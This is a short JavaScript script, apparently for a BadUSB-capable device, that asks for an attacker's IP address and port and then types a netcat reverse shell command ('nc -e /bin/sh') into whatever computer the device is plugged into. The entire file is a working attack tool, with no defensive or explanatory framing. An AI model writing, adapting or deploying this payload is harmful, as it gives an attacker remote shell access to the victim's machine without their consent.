var dialog = require("dialog");
var badusb = require("badusb");

var ip = dialog.prompt("",15,"IP:")
var port = dialog.prompt("",5,"Port:");
if (ip && port) {
    dialog.info("Connecting to " + ip + ":" + port);
    console.log("Connecting to " + ip + ":" + port);
}

//Netcat reverse shell command
var cmd = "ip=" + ip + ";port=" + port + ";nc -e /bin/sh $ip $port";

if (badusb.setup()) {
    badusb.println(cmd);
    console.log("BadUSB mode enabled");
} else {
    dialog.info("BadUSB not available");
    console.log("BadUSB not available");
}